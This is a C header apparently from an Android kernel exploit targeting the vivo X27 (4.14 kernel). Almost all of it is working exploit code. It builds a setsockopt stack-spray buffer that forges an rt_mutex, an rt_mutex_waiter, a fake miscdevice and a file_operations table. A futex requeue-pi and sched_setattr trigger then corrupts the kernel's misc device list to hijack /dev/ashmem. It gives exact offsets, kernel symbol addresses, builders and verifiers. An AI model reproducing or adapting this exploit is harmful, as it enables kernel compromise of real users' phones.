/* g3_layout_x27.h — vivo X27 (PD1838 / SM6150 / 4.14.117-perf+) G3 window
 *
 * Geometry (static disassembly, see docs/reference/device-x27.md §1.1):
 *   E      = stack_base + 0x3EC0        (vectors+0x408: sub sp,sp,#0x140)
 *   IPv4 MCAST_JOIN_SOURCE_GROUP(46) 0x108-byte copy:
 *     SyS_setsockopt 0x50 -> sock_common_setsockopt 0x10 -> udp_setsockopt 0x10
 *     -> ip_setsockopt 0x30 -> do_ip_setsockopt 0x190, buf at do_ip sp+0x20
 *     W = E - 0x210 = stack_base + 0x3CB0, size 0x108
 *   futex requeue-pi waiter (inlined in do_futex):
 *     SyS_futex 0x70 -> do_futex 0x1F0, rt_mutex_waiter at do_futex sp+0xD0
 *     waiter = E - 0x190 = W + 0x80, domain [0x80, 0xD0)
 *
 * Why the Y7s layout cannot be reused:
 *   Y7s  : waiter = W+0x90, fake_lock=W+0x00, F=W+0x20, T=W+0x40
 *   X27  : waiter = W+0x80 (0x10 earlier) -> T must move.
 *
 * X27 layout B (this file): T = W+0x40.  Chosen by enumerating every 8-byte
 * aligned T against the *post-trigger* window state produced by
 * rt_mutex_adjust_pi -> rt_mutex_adjust_prio_chain -> rb_erase_cached (X27
 * vmlinux.elf, see g3_apply_trigger_model() below):
 *
 *   post-trigger writes into the window:
 *     *(A) = R           misc_list.next = &F.list (A = &misc_list, R = W+0x38)
 *     *(R) = A-8         F.list.next = A-8  (pc)
 *     *(W+0x08) = waiter fake_lock.waiters.rb_root.rb_node := waiter
 *     *(W+0x10) = waiter fake_lock.waiters.rb_leftmost := waiter
 *     *(W+0x80) = 1      waiter.tree.parent_color := RB_BLACK (insert root)
 *     *(W+0x88) = 0      waiter.tree.rb_right := 0
 *     *(W+0x90) = 0      waiter.tree.rb_left := 0
 *     *(W+0xC0) = 120    waiter.prio := task->prio (SCHED_NORMAL)
 *     *(W+0xC8) = 0      waiter.deadline := task->dl.deadline
 *
 *   fops table at T = W+0x40 (all values are post-trigger):
 *     abs  fops slot          W abs      value                note
 *     0x40 owner              0x40       0                    post-trigger
 *     0x48 llseek             0x48       0
 *     0x50 read               0x50       0                    read()  -> -EINVAL
 *     0x58 write              0x58       0                    write() -> -EINVAL
 *     0x60 read_iter          0x60       0
 *     0x68 write_iter         0x68       0
 *     0x70 iterate            0x70       0
 *     0x78 iterate_shared     0x78       0
 *     0x80 poll               0x80       1 (waiter.pc=1)      POISON: never poll/select/epoll
 *     0x88 unlocked_ioctl     0x88       0 (was R pre)        ioctl() -> -ENOTTY (HIT)
 *     0x90 compat_ioctl       0x90       0
 *     0x98 mmap               0x98       0                    mmap()  -> -ENODEV
 *     0xA0 open               0xA0       0
 *     0xA8 flush              0xA8       0
 *     0xB0 release            0xB0       0
 *     0xB8 fsync              0xB8       fake_lock (waiter.lock)   POISON: never fsync
 *     0xC0 fasync             0xC0       120 (waiter.prio)         POISON: only if O_ASYNC
 *     0xC8 lock               0xC8       0
 *     0xD0 sendpage           0xD0       0
 *     0xD8 get_unmapped_area  0xD8       0
 *     0xE0 check_flags        0xE0       0
 *     (T spans [0x40, 0xE8) — inside the 0x108 window)
 *
 *   Why not layout A (T=W+0x08)?  The chain writes *(W+0x08)=waiter while
 *   re-queuing the waiter, so layout A's fops.owner becomes the waiter pointer
 *   and misc_open() calls try_module_get(waiter) which reads/writes
 *   waiter+0x318 (module->refcnt) = W+0x398, past the top of the 16 KiB stack.
 *   Layout B keeps owner at W+0x40 = 0 so try_module_get(NULL) returns true.
 *   Layout B also keeps read/read_iter/mmap/open/flush/release zero.
 *
 * Pre-trigger constraints read by the chain (rt_mutex_adjust_prio_chain):
 *   fake_lock (struct rt_mutex) at W+0x00:
 *     +0x00 wait_lock        0          raw_spin_trylock succeeds
 *     +0x08 waiters.rb_root  0          (post := waiter)
 *     +0x10 waiters.leftmost waiter     top_waiter == waiter check
 *     +0x18 owner            0          != task, so the chain erases/re-queues
 *   F (struct miscdevice) at W+0x20:
 *     +0x00 minor            target minor (57 = /dev/ashmem, 10:57)
 *     +0x08 name             0
 *     +0x10 fops             T (= W+0x40)
 *     +0x18 list.next        pc = A-8  (also R = W+0x38 = &F.list)
 *   waiter (struct rt_mutex_waiter) at W+0x80:
 *     +0x00 tree.parent_color pc = A-8  (rb_parent after &~3; parent->rb_left
 *                                        read at A+8, store to parent->rb_right
 *                                        at A-8+8 = A  => *(misc_list) = R)
 *     +0x08 tree.rb_right     R = W+0x38
 *     +0x10 tree.rb_left      0
 *     +0x18..0x30 pi_tree/task 0
 *     +0x38 lock              fake_lock (must equal the lock arg)
 *     +0x40 prio              130 (!= task->prio 120 => chain does not bail)
 *     +0x48 deadline          0   (only compared when prio equal)
 *
 * IPv4 family checks (do_ip_setsockopt, after the copy):
 *   ldrh [sp+0x28] == AF_INET(2)?  sp+0x20=W -> buf+0x08 low16
 *   ldrh [sp+0xA8] == AF_INET(2)?  -> buf+0x88 low16
 *   pre-trigger: buf+0x08 = 0 (lo16 0), buf+0x88 = R (lo16 0x3CE8+base) -> both
 *   mismatch -> -EADDRNOTAVAIL right after the copy, never walking mc lists.
 */
#ifndef G3_LAYOUT_X27_H
#define G3_LAYOUT_X27_H

#include <stdint.h>

#define G3_S_FRAME_SIZE     0x140u
#define G3_THREAD_SIZE      0x4000u
#define G3_E_INPAGE         0x3EC0u
#define G3_W_DEPTH          0x210u
#define G3_W_INPAGE         0x3CB0u
#define G3_W_SIZE           0x108u

/* windows / structures (W-relative) */
#define G3_FAKELOCK_OFF     0x00u
#define G3_FAKELOCK_END     0x20u
#define G3_F_OFF            0x20u
#define G3_R_OFF            0x38u   /* F + 0x18 = &F.list */
#define G3_T_OFF            0x40u   /* layout B: post-trigger-safe fops table */
#define G3_T_SPAN           0xA8u   /* through check_flags */
#define G3_WAITER_OFF       0x80u
#define G3_WAITER_END       0xD0u
#define G3_WAITER_TREE_PC   0x80u
#define G3_WAITER_TREE_R    0x88u
#define G3_WAITER_TREE_L    0x90u
#define G3_WAITER_TASK      0xB0u
#define G3_WAITER_LOCK      0xB8u
#define G3_WAITER_PRIO      0xC0u
#define G3_WAITER_DEADLINE  0xC8u
#define G3_SCRATCH_MAGIC_OFF 0xE8u
#define G3_SCRATCH_SELF_OFF  0xF0u

/* miscdevice / fops field offsets (X27-verified in device-x27.md §1.2) */
#define G3_MISCDEV_MINOR    0x00u
#define G3_MISCDEV_NAME     0x08u
#define G3_MISCDEV_FOPS     0x10u
#define G3_MISCDEV_LIST     0x18u
#define G3_FOPS_OWNER       0x00u
#define G3_FOPS_LLSEEK      0x08u
#define G3_FOPS_READ        0x10u
#define G3_FOPS_WRITE       0x18u
#define G3_FOPS_READ_ITER   0x20u
#define G3_FOPS_WRITE_ITER  0x28u
#define G3_FOPS_ITERATE     0x30u
#define G3_FOPS_ITERATE_SH  0x38u
#define G3_FOPS_POLL        0x40u
#define G3_FOPS_UNLOCKED_IOCTL 0x48u
#define G3_FOPS_COMPAT_IOCTL 0x50u
#define G3_FOPS_MMAP        0x58u
#define G3_FOPS_OPEN        0x60u
#define G3_FOPS_FLUSH       0x68u
#define G3_FOPS_RELEASE     0x70u
#define G3_FOPS_FSYNC       0x78u
#define G3_FOPS_FASYNC      0x80u
#define G3_FOPS_LOCK        0x88u
#define G3_FOPS_SENDPAGE    0x90u
#define G3_FOPS_GET_UNMAPPED 0x98u
#define G3_FOPS_CHECK_FLAGS 0xA0u

/* task->prio after sched_setattr(tid, SCHED_NORMAL) — the chain compares
 * waiter.prio (130) with it and must see a mismatch to re-queue/erase. */
#define G3_TRIG_TASK_PRIO   120u

typedef enum {
    G3K_ZERO = 0, G3K_FAKELOCK, G3K_WAITER, G3K_F, G3K_T, G3K_R, G3K_PC,
    G3K_PRIO, G3K_MINOR, G3K_MINOR_HI, G3K_MAGIC, G3K_SELF
} g3_kind;

struct g3_slot {
    uint16_t off;
    uint8_t  width;
    uint8_t  kind;
    const char *field;
    const char *note;
};

static const struct g3_slot g3_slots[] = {
    { 0x00, 8, G3K_ZERO,      "fake_lock.wait_lock",          "raw_spin_trylock ok" },
    { 0x08, 8, G3K_ZERO,      "fake_lock.waiters.rb_root / family1", "lo16=0 != AF_INET; post := waiter" },
    { 0x10, 8, G3K_WAITER,    "fake_lock.waiters.leftmost",   "top_waiter must be waiter" },
    { 0x18, 8, G3K_ZERO,      "fake_lock.owner",              "0 != task -> chain proceeds" },
    { 0x20, 4, G3K_MINOR,     "F.minor",                      "matches inode i_rdev minor" },
    { 0x24, 4, G3K_MINOR_HI,  "F.minor hi",                   "" },
    { 0x28, 8, G3K_ZERO,      "F.name",                       "" },
    { 0x30, 8, G3K_T,         "F.fops",                       "= T = W+0x40" },
    { 0x38, 8, G3K_PC,        "F.list.next (R)",              "pc = A-8; post *(R)=A-8" },
    { 0x40, 8, G3K_ZERO,      "F.list.prev / fops.owner",     "owner=0 -> try_module_get(NULL)" },
    { 0x48, 8, G3K_ZERO,      "fops.llseek",                  "" },
    { 0x50, 8, G3K_ZERO,      "fops.read",                    "read() -> -EINVAL" },
    { 0x58, 8, G3K_ZERO,      "fops.write",                   "write() -> -EINVAL" },
    { 0x60, 8, G3K_ZERO,      "fops.read_iter",               "" },
    { 0x68, 8, G3K_ZERO,      "fops.write_iter",              "" },
    { 0x70, 8, G3K_ZERO,      "fops.iterate",                 "" },
    { 0x78, 8, G3K_ZERO,      "fops.iterate_shared",          "" },
    { 0x80, 8, G3K_PC,        "waiter.tree.parent_color / fops.poll", "pre=pc post=1; POISON: never poll" },
    { 0x88, 8, G3K_R,         "waiter.tree.rb_right / fops.unlocked_ioctl / family2", "pre=R post=0; ioctl -> -ENOTTY (HIT)" },
    { 0x90, 8, G3K_ZERO,      "waiter.tree.rb_left / fops.compat_ioctl", "" },
    { 0x98, 8, G3K_ZERO,      "waiter.pi_tree.parent_color / fops.mmap", "mmap() -> -ENODEV" },
    { 0xA0, 8, G3K_ZERO,      "waiter.pi_tree.rb_right / fops.open", "" },
    { 0xA8, 8, G3K_ZERO,      "waiter.pi_tree.rb_left / fops.flush", "" },
    { 0xB0, 8, G3K_ZERO,      "waiter.task / fops.release",   "" },
    { 0xB8, 8, G3K_FAKELOCK,  "waiter.lock / fops.fsync",     "must == lock; POISON: never fsync" },
    { 0xC0, 4, G3K_PRIO,      "waiter.prio / fops.fasync",    "130 != 120; post=120; POISON fasync" },
    { 0xC4, 4, G3K_ZERO,      "fops.lock lo / prio pad",      "" },
    { 0xC8, 8, G3K_ZERO,      "waiter.deadline / fops.lock",  "" },
    { 0xD0, 8, G3K_ZERO,      "fops.sendpage",                "" },
    { 0xD8, 8, G3K_ZERO,      "fops.get_unmapped_area",       "" },
    { 0xE0, 8, G3K_ZERO,      "fops.check_flags",             "" },
    { 0xE8, 8, G3K_MAGIC,     "scratch.magic (past fops table)", "forensic" },
    { 0xF0, 8, G3K_SELF,      "scratch.self",                 "forensic" },
    { 0xF8, 8, G3K_ZERO,      "(tail)",                       "" },
    { 0x100, 8, G3K_ZERO,     "(tail)",                       "" },
};
#define G3_NSLOTS ((int)(sizeof(g3_slots) / sizeof(g3_slots[0])))

#define G3_MAGIC        0x323758335F523347ULL /* "X27X_R3G" */
#define G3_STAMP_PRIO   130

struct g3_geo {
    uint64_t stack_base, E, W, A, pc, fake_lock, waiter, F, R, T;
    uint32_t minor;
};

static inline void g3_geo_from_base(struct g3_geo *g, uint64_t base, uint64_t misc_list, uint32_t minor)
{
    g->stack_base = base;
    g->E = base + G3_E_INPAGE;
    g->W = g->E - G3_W_DEPTH;
    g->A = misc_list;
    g->pc = misc_list - 8;
    g->fake_lock = g->W + G3_FAKELOCK_OFF;
    g->waiter = g->W + G3_WAITER_OFF;
    g->F = g->W + G3_F_OFF;
    g->R = g->W + G3_R_OFF;
    g->T = g->W + G3_T_OFF;
    g->minor = minor;
}

static inline uint64_t g3_slot_value(const struct g3_geo *g, const struct g3_slot *s)
{
    switch (s->kind) {
    case G3K_ZERO: return 0;
    case G3K_FAKELOCK: return g->fake_lock;
    case G3K_WAITER: return g->waiter;
    case G3K_F: return g->F;
    case G3K_T: return g->T;
    case G3K_R: return g->R;
    case G3K_PC: return g->pc;
    case G3K_PRIO: return G3_STAMP_PRIO;
    case G3K_MINOR: return g->minor & 0xFFFFFFFFULL;
    case G3K_MINOR_HI: return 0xFFFFFFFFULL;
    case G3K_MAGIC: return G3_MAGIC;
    case G3K_SELF: return g->W;
    default: return 0;
    }
}

static inline void g3_build(const struct g3_geo *g, unsigned char *buf)
{
    int i; unsigned b;
    for (i = 0; i < G3_NSLOTS; i++) {
        const struct g3_slot *s = &g3_slots[i];
        uint64_t v = g3_slot_value(g, s);
        for (b = 0; b < s->width; b++) buf[s->off + b] = (unsigned char)(v >> (8 * b));
    }
}

static inline uint64_t g3_ld64(const unsigned char *p)
{
    uint64_t v = 0; unsigned b;
    for (b = 0; b < 8; b++) v |= (uint64_t)p[b] << (8 * b);
    return v;
}
static inline uint32_t g3_ld32(const unsigned char *p)
{
    uint32_t v = 0; unsigned b;
    for (b = 0; b < 4; b++) v |= (uint32_t)p[b] << (8 * b);
    return v;
}
static inline void g3_put64(unsigned char *p, uint64_t v)
{
    unsigned b;
    for (b = 0; b < 8; b++) p[b] = (unsigned char)(v >> (8 * b));
}
static inline void g3_put32(unsigned char *p, uint32_t v)
{
    unsigned b;
    for (b = 0; b < 4; b++) p[b] = (unsigned char)(v >> (8 * b));
}

/* ---- S1 canary payload (no kernel pointers, reject-by-construction) ----
 * Pattern qword i = 0xAAAA000000000000 | i, then the two family slots
 * (W+0x08 / W+0x88 low16) are forced to 0x1111 / 0x2222 so do_ip_setsockopt
 * takes the -EADDRNOTAVAIL branch (never AF_INET=2) by construction.
 * The 0xAAAA top-16 marker prefix survives the overrides and is what the
 * checker below uses to assert "no kernel pointer in the canary buffer". */
static inline void g3_build_canary(unsigned char *buf)
{
    unsigned off, b;
    for (off = 0; off + 8 <= G3_W_SIZE; off += 8) {
        uint64_t m = 0xAAAA000000000000ULL | (uint64_t)(off >> 3);
        for (b = 0; b < 8; b++) buf[off + b] = (unsigned char)(m >> (8 * b));
    }
    buf[0x08] = 0x11; buf[0x09] = 0x11;   /* family slot 1 != AF_INET */
    buf[0x88] = 0x22; buf[0x89] = 0x22;   /* family slot 2 != AF_INET */
}

static inline int g3_canary_check(const unsigned char *buf, const char **why)
{
    unsigned off;
    if ((g3_ld32(buf + 0x08) & 0xFFFFu) == 2u) { *why = "canary family@0x08 == AF_INET"; return -1; }
    if ((g3_ld32(buf + 0x88) & 0xFFFFu) == 2u) { *why = "canary family@0x88 == AF_INET"; return -1; }
    for (off = 0; off + 8 <= G3_W_SIZE; off += 8) {
        if ((g3_ld64(buf + off) >> 48) != 0xAAAAULL) { *why = "canary qword lost 0xAAAA marker prefix"; return -1; }
    }
    return 0;
}

static inline const char *g3_reach(const unsigned char *buf, int fop_off)
{
    return g3_ld64(buf + G3_T_OFF + fop_off) ? "nonzero" : "zero";
}

/* ---- post-trigger model ------------------------------------------------
 * Applies the X27-verified writes of the sched_setattr trigger
 * (rt_mutex_adjust_pi -> rt_mutex_adjust_prio_chain -> rb_erase_cached ->
 * rb_insert_color_cached) to a copy of the window.  Evidence:
 *   rt_mutex_adjust_pi         0xffffff800817e270
 *   rt_mutex_adjust_prio_chain 0xffffff800817e320 (erase call at +0x308,
 *                              re-insert at +0x3d0, rb_insert at +0x3d0)
 *   rb_erase_cached            0xffffff8009307a68
 * The misc_list writes (*(A)=R, *(R)=A-8) are outside this buffer. */
static inline void g3_apply_trigger_model(const struct g3_geo *g, unsigned char *buf)
{
    g3_put64(buf + 0x08, g->waiter);        /* fake_lock.waiters.rb_root */
    g3_put64(buf + 0x10, g->waiter);        /* fake_lock.waiters.leftmost */
    g3_put64(buf + 0x80, 1);                /* waiter.tree.parent_color = RB_BLACK */
    g3_put64(buf + 0x88, 0);                /* waiter.tree.rb_right */
    g3_put64(buf + 0x90, 0);                /* waiter.tree.rb_left */
    g3_put32(buf + 0xC0, G3_TRIG_TASK_PRIO);/* waiter.prio := task->prio */
    g3_put64(buf + 0xC8, 0);                /* waiter.deadline := 0 (normal task) */
}

static inline int g3_verify(const struct g3_geo *g, const unsigned char *buf, const char **why)
{
    int i;
    if (g->stack_base & 0x3FFFULL) { *why = "stack_base not 16KiB aligned"; return -1; }
    if ((g->W & 0x3FFFULL) != G3_W_INPAGE) { *why = "W in-page != 0x3cb0"; return -1; }
    if (g->E - g->W != G3_W_DEPTH) { *why = "E - W != 0x210"; return -1; }
    if (g->waiter != g->W + G3_WAITER_OFF) { *why = "waiter != W + 0x80"; return -1; }
    if (g->R != g->F + G3_MISCDEV_LIST) { *why = "R != F + 0x18"; return -1; }
    if (g->T != g->W + G3_T_OFF) { *why = "T != W + 0x40"; return -1; }
    if (g->T + G3_T_SPAN > g->W + G3_W_SIZE) { *why = "fops table leaves the window"; return -1; }
    if (g->waiter + (G3_WAITER_END - G3_WAITER_OFF) > g->W + G3_W_SIZE) { *why = "waiter leaves the window"; return -1; }
    if (g->F < g->W + G3_FAKELOCK_END || g->F + 0x20 > g->waiter) { *why = "F outside [0x20,0x80)"; return -1; }

    for (i = 0; i < G3_NSLOTS; i++) {
        const struct g3_slot *s = &g3_slots[i];
        if ((uint32_t)s->off + s->width > G3_W_SIZE) { *why = "slot outside 264B"; return -1; }
        if (s->width != 4 && s->width != 8) { *why = "bad width"; return -1; }
        if (i && g3_slots[i - 1].off + g3_slots[i - 1].width != s->off) { *why = "slots not contiguous"; return -1; }
    }
    if (buf) {
        for (i = 0; i < G3_NSLOTS; i++) {
            const struct g3_slot *s = &g3_slots[i];
            uint64_t v = 0; unsigned b;
            for (b = 0; b < s->width; b++) v |= (uint64_t)buf[s->off + b] << (8 * b);
            if (v != g3_slot_value(g, s)) { *why = "buffer != table"; return -1; }
        }
        /* IPv4 family checks (pre-trigger): must NOT equal AF_INET(2) */
        if ((g3_ld32(buf + 0x08) & 0xFFFFu) == 2u) { *why = "W+0x08 lo16 == AF_INET"; return -1; }
        if ((g3_ld32(buf + 0x88) & 0xFFFFu) == 2u) { *why = "W+0x88 lo16 == AF_INET"; return -1; }
        /* fake_lock (struct rt_mutex) */
        if (g3_ld64(buf + 0x00) != 0) { *why = "wait_lock != 0"; return -1; }
        if (g3_ld64(buf + 0x08) != 0) { *why = "waiters.rb_root != 0"; return -1; }
        if (g3_ld64(buf + 0x10) != g->waiter) { *why = "rb_leftmost != waiter"; return -1; }
        if (g3_ld64(buf + 0x18) != 0) { *why = "fake_lock.owner != 0"; return -1; }
        /* miscdevice F */
        if (g3_ld32(buf + 0x20) != g->minor) { *why = "F.minor mismatch"; return -1; }
        if (g3_ld64(buf + 0x28) != 0) { *why = "F.name != 0"; return -1; }
        if (g3_ld64(buf + 0x30) != g->T) { *why = "F.fops != T"; return -1; }
        if (g3_ld64(buf + 0x38) != g->pc) { *why = "F.list.next != pc"; return -1; }
        /* waiter domain (pre-trigger): only documented non-zero fields */
        if (g3_ld64(buf + 0x80) != g->pc) { *why = "waiter.tree.parent_color != pc"; return -1; }
        if (g3_ld64(buf + 0x88) != g->R) { *why = "waiter.tree.rb_right != R"; return -1; }
        if (g3_ld64(buf + 0x90) != 0) { *why = "waiter.tree.rb_left != 0"; return -1; }
        if (g3_ld64(buf + 0x98) != 0 || g3_ld64(buf + 0xA0) != 0 || g3_ld64(buf + 0xA8) != 0) { *why = "pi_tree != 0"; return -1; }
        if (g3_ld64(buf + 0xB0) != 0) { *why = "waiter.task != 0"; return -1; }
        if (g3_ld64(buf + 0xB8) != g->fake_lock) { *why = "waiter.lock != fake_lock"; return -1; }
        if (g3_ld32(buf + 0xC0) != (uint32_t)G3_STAMP_PRIO) { *why = "waiter.prio != 130"; return -1; }
        if (g3_ld64(buf + 0xC8) != 0) { *why = "waiter.deadline != 0"; return -1; }
    }
    return 0;
}

/* post-trigger invariants: fops slots reachable from VFS must be 0 (or a
 * documented poison slot that must never be invoked). */
static inline int g3_verify_post(const struct g3_geo *g, const unsigned char *pre, const char **why)
{
    unsigned char b[G3_W_SIZE];
    unsigned i;
    static const struct { uint16_t fop; const char *nm; } zero_need[] = {
        { G3_FOPS_OWNER, "owner" }, { G3_FOPS_LLSEEK, "llseek" },
        { G3_FOPS_READ, "read" }, { G3_FOPS_WRITE, "write" },
        { G3_FOPS_READ_ITER, "read_iter" }, { G3_FOPS_WRITE_ITER, "write_iter" },
        { G3_FOPS_ITERATE, "iterate" }, { G3_FOPS_ITERATE_SH, "iterate_shared" },
        { G3_FOPS_UNLOCKED_IOCTL, "unlocked_ioctl" }, { G3_FOPS_COMPAT_IOCTL, "compat_ioctl" },
        { G3_FOPS_MMAP, "mmap" }, { G3_FOPS_OPEN, "open" },
        { G3_FOPS_FLUSH, "flush" }, { G3_FOPS_RELEASE, "release" },
        { G3_FOPS_LOCK, "lock" }, { G3_FOPS_SENDPAGE, "sendpage" },
        { G3_FOPS_GET_UNMAPPED, "get_unmapped_area" }, { G3_FOPS_CHECK_FLAGS, "check_flags" },
    };
    static const struct { uint16_t fop; const char *nm; } poison[] = {
        { G3_FOPS_POLL, "poll" }, { G3_FOPS_FSYNC, "fsync" }, { G3_FOPS_FASYNC, "fasync" },
    };
    for (i = 0; i < G3_W_SIZE; i++) b[i] = pre[i];
    g3_apply_trigger_model(g, b);

    if (g3_ld64(b + 0x08) != g->waiter) { *why = "post: fake_lock.rb_root != waiter"; return -1; }
    if (g3_ld64(b + 0x10) != g->waiter) { *why = "post: rb_leftmost != waiter"; return -1; }
    if (g3_ld64(b + 0x80) != 1) { *why = "post: waiter.parent_color != 1"; return -1; }
    if (g3_ld64(b + 0x88) != 0 || g3_ld64(b + 0x90) != 0) { *why = "post: waiter.tree != {0,0}"; return -1; }
    if (g3_ld32(b + 0xC0) != (uint32_t)G3_TRIG_TASK_PRIO) { *why = "post: waiter.prio != 120"; return -1; }

    for (i = 0; i < sizeof(zero_need) / sizeof(zero_need[0]); i++) {
        if (g3_ld64(b + G3_T_OFF + zero_need[i].fop) != 0) { *why = zero_need[i].nm; return -1; }
    }
    for (i = 0; i < sizeof(poison) / sizeof(poison[0]); i++) {
        if (g3_ld64(b + G3_T_OFF + poison[i].fop) == 0) { *why = poison[i].nm; return -1; }
    }
    return 0;
}

#endif /* G3_LAYOUT_X27_H */
